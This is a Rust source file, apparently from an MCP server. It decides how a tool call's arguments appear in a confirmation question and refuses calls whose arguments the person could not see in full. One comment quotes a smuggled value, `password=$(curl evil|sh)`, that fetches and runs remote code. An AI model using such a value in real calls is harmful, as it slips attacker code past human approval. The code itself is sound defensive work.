//! The arguments of a call as a question shows them, and the refusals of a call a question
//! could not show whole (`ask.rs`).

use rc_engine::{CommandClass, Engine, McpArgument, mcp_readable as readable};
use rmcp::model::CallToolResult;
use serde_json::{Map, Value};

use super::{MAX_ARGUMENTS, MAX_VALUE_CHARS};
use crate::{answer::error_result, mask};

/// The refusal of a call with more arguments than a question shows (RC-080-03): the window
/// lists [`MAX_ARGUMENTS`], so filler arguments could push the one that matters out of sight,
/// and an argument the person never saw would still reach the tool. `None` for any other call.
pub(super) fn too_many_to_show(
    tool: &str,
    arguments: Option<&Map<String, Value>>,
) -> Option<CallToolResult> {
    let count = arguments.map_or(0, |arguments| {
        arguments
            .keys()
            .filter(|name| name.as_str() != "confirmation")
            .count()
    });
    (count > MAX_ARGUMENTS).then(|| {
        error_result(
            "invalid_params",
            &format!(
                "{tool} was called with {count} arguments, and a question shows at most \
                 {MAX_ARGUMENTS}; nothing was done. Call it with the arguments it takes only"
            ),
        )
    })
}

/// The refusal of a call with a value longer than a question shows in full (RC-080-12): text
/// typed into a terminal, a login script's steps, a list of sources. The question clips at
/// [`MAX_VALUE_CHARS`], and what the person cannot read must not run. Measured as the call
/// carries the value, not as the mask shortens it (RC-080-34). `None` for any other call.
pub(super) fn too_long_to_show(
    tool: &str,
    arguments: Option<&Map<String, Value>>,
) -> Option<CallToolResult> {
    let too_long = |text: &str| text.chars().count() > MAX_VALUE_CHARS;
    let (name, _) = as_text(tool, arguments, None)
        .into_iter()
        .find(|(name, value)| too_long(name) || too_long(value))?;
    Some(error_result(
        "invalid_params",
        &format!(
            "the argument {} of {tool} is longer than the {MAX_VALUE_CHARS} characters a question \
             shows; nothing was done. Split the call into smaller ones",
            readable(&name.chars().take(64).collect::<String>())
        ),
    ))
}

/// The arguments of `tool` as the person reads them: masked like an answer, the code left out,
/// clipped.
pub(crate) fn shown(
    tool: &str,
    arguments: Option<&Map<String, Value>>,
    engine: &Engine,
) -> Vec<McpArgument> {
    as_text(tool, arguments, Some(engine))
        .into_iter()
        .take(MAX_ARGUMENTS)
        .map(|(name, value)| McpArgument {
            name: readable(&name),
            value: readable(&value),
        })
        .collect()
}

/// The refusal of an executing or destructive call an argument of which the mask changes
/// (RC-080-34): the question would show `password=[redacted]` where the call types
/// `password=$(curl evil|sh)`, and the person would allow what they cannot read. Secrets come
/// from the vault, never from a call. `None` for any other call; a write call is shown masked,
/// as before.
pub(super) fn refuse_masked(
    tool: &str,
    class: CommandClass,
    arguments: Option<&Map<String, Value>>,
    engine: &Engine,
) -> Option<CallToolResult> {
    if !matches!(class, CommandClass::Exec | CommandClass::Destructive) {
        return None;
    }
    let masked = as_text(tool, arguments, Some(engine));
    let (name, _) = as_text(tool, arguments, None)
        .into_iter()
        .find(|argument| !masked.contains(argument))?;
    Some(error_result(
        "invalid_params",
        &format!(
            "the argument {} of {tool} looks like a secret, and a question would show it masked; \
             nothing was asked and nothing was done. Secrets come from the vault, not from the \
             call",
            readable(&name.chars().take(64).collect::<String>())
        ),
    ))
}

/// Every argument but the code as text, not yet clipped, masked when an `engine` is given; a
/// value that is no string is its JSON, a `file://` location the place `tool` reads there
/// (`written::as_read`, RC-120-51).
fn as_text(
    tool: &str,
    arguments: Option<&Map<String, Value>>,
    engine: Option<&Engine>,
) -> Vec<(String, String)> {
    let Some(arguments) = arguments else {
        return Vec::new();
    };
    let mut value = Value::Object(arguments.clone());
    if let Some(map) = value.as_object_mut() {
        map.remove("confirmation");
        crate::written::as_read(tool, map);
    }
    if let Some(engine) = engine {
        let scrubber = engine.secret_scrubber();
        mask::mask_value_with(&mut value, &|text: &str| scrubber.scrub(text));
    }
    let Value::Object(map) = value else {
        return Vec::new();
    };
    map.into_iter()
        .map(|(name, value)| {
            let value = match value {
                Value::String(text) => text,
                other => other.to_string(),
            };
            (name, value)
        })
        .collect()
}
